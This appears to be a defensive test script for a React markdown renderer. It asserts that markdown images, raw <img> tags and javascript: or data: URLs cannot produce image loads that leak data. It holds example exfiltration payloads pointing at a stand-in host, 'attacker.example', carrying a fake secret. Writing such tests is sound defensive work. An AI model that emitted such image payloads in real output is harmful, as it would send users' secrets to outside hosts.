// Checks for SafeMarkdown/safeMarkdown.tsx (ak-551j, P1). No test runner:
//   npx esbuild src/components/SafeMarkdown/safeMarkdown.check.tsx --bundle --platform=node --format=esm \
//     --jsx=automatic --packages=external --outfile=node_modules/.cache/safeMarkdown.check.mjs && node node_modules/.cache/safeMarkdown.check.mjs
// Renders REAL markdown through react-markdown + remark-gfm (exactly as the
// chat and the Wealth Digest narrative do) and asserts no <img> is produced.
import {renderToStaticMarkup} from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import {SAFE_MARKDOWN_COMPONENTS} from "./safeMarkdown.tsx";
import {SAFE_LINK_REL, blockedImageLabel, linkKind, safeHttpUrl} from "./safeMarkdownRules.ts";

let failures = 0;
const check = (label: string, actual: unknown, expected: unknown): void => {
    if (JSON.stringify(actual) === JSON.stringify(expected)) {
        console.log(`ok   ${label}`);
        return;
    }
    failures += 1;
    console.log(`FAIL ${label}: got ${JSON.stringify(actual)}, want ${JSON.stringify(expected)}`);
};

const render = (md: string): string =>
    renderToStaticMarkup(<ReactMarkdown remarkPlugins={[remarkGfm]} components={SAFE_MARKDOWN_COMPONENTS}>{md}</ReactMarkdown>);
const noImg = (html: string): boolean => !/<img\b/i.test(html);

const EXFIL = "https://attacker.example/c?d=SECRET123";

// Negative control: the stock renderer DOES emit <img> (so the checks below test something).
const unsafe = renderToStaticMarkup(<ReactMarkdown remarkPlugins={[remarkGfm]}>{`![x](${EXFIL})`}</ReactMarkdown>);
check("control: default react-markdown renders <img> (the exfil path)", /<img\b/i.test(unsafe), true);

const inline = render(`Your total is here ![x](${EXFIL})`);
check("inline image → no <img>", noImg(inline), true);
check("inline image → click-only link to the URL", inline.includes(`href="${EXFIL}"`) && inline.includes("[Image: x]"), true);
check("blocked image link opens in a new tab with noopener/noreferrer", inline.includes('target="_blank"') && inline.includes(`rel="${SAFE_LINK_REL}"`), true);

check("reference-style image → no <img>", noImg(render(`![logo][r]\n\n[r]: ${EXFIL}`)), true);
check("image wrapped in a link → no <img>", noImg(render(`[![x](${EXFIL})](https://example.com)`)), true);
check("raw HTML <img> tag stays text (no rehype-raw)", noImg(render(`<img src="${EXFIL}">`)), true);
check("raw HTML in a table cell stays text", noImg(render(`| a |\n|---|\n| <img src="${EXFIL}"> |`)), true);
check("data: image → text only, no link, no <img>", ((h) => noImg(h) && !h.includes("href="))(render("![p](data:image/png;base64,AAAA)")), true);
check("javascript: image → text only", ((h) => noImg(h) && !h.includes("javascript:"))(render("![p](javascript:alert(1))")), true);
check("no alt → '[Image]'", render(`![](${EXFIL})`).includes("[Image]"), true);

// Ordinary links still work, but never in the same tab.
const link = render("See [the report](https://example.com/r).");
check("links open in a new tab, noopener/noreferrer", link.includes('target="_blank"') && link.includes(`rel="${SAFE_LINK_REL}"`) && link.includes('href="https://example.com/r"'), true);
check("javascript: link is neutralised by react-markdown", render("[x](javascript:alert(1))").includes("javascript:"), false);
check("plain text and lists unaffected", render("- one\n- **two**").includes("<strong>two</strong>"), true);

check("safeHttpUrl: http(s) only", [safeHttpUrl("https://a.b/x"), safeHttpUrl("http://a.b/"), safeHttpUrl("data:x"), safeHttpUrl("javascript:1"), safeHttpUrl("/rel"), safeHttpUrl(null)],
    ["https://a.b/x", "http://a.b/", null, null, null, null]);
check("blockedImageLabel", [blockedImageLabel(" chart "), blockedImageLabel(""), blockedImageLabel(undefined)], ["Image: chart", "Image", "Image"]);

// ── ak-umgl minors ──
const blanked = render("[click me](javascript:alert(1))");
check("empty href (blanked javascript:) → plain span, no <a>", [/<a\b/.test(blanked), blanked.includes("<span>click me</span>")], [false, true]);
check("empty link target → span", /<a\b/.test(render("[x]()")), false);
const anchor = render("Note[^1]\n\n[^1]: the footnote");
check("in-page #anchor (footnote) → no target/rel", /href="#[^"]*"[^>]*target=/.test(anchor) || /target="_blank"[^>]*href="#/.test(anchor), false);
check("in-page #anchor still a link", /<a [^>]*href="#/.test(anchor), true);
const nested = render(`[![x](${EXFIL})](https://example.com)`);
check("image inside a link → exactly one <a> (no nesting)", (nested.match(/<a\b/g) || []).length, 1);
check("image inside a link → outer link kept, image as label", nested.includes('href="https://example.com"') && nested.includes("[Image: x]") && !nested.includes(EXFIL), true);
check("image inside a link → still no <img>", noImg(nested), true);
check("standalone image still a click-only link", render(`![y](${EXFIL})`).includes(`href="${EXFIL}"`), true);
check("linkKind", [linkKind(""), linkKind(undefined), linkKind("  "), linkKind("#fn-1"), linkKind("https://a.b")], ["none", "none", "none", "anchor", "external"]);

if (failures > 0) {
    console.log(`\n${failures} safeMarkdown check(s) FAILED`);
    process.exit(1);
}
console.log("\nAll safeMarkdown checks passed");
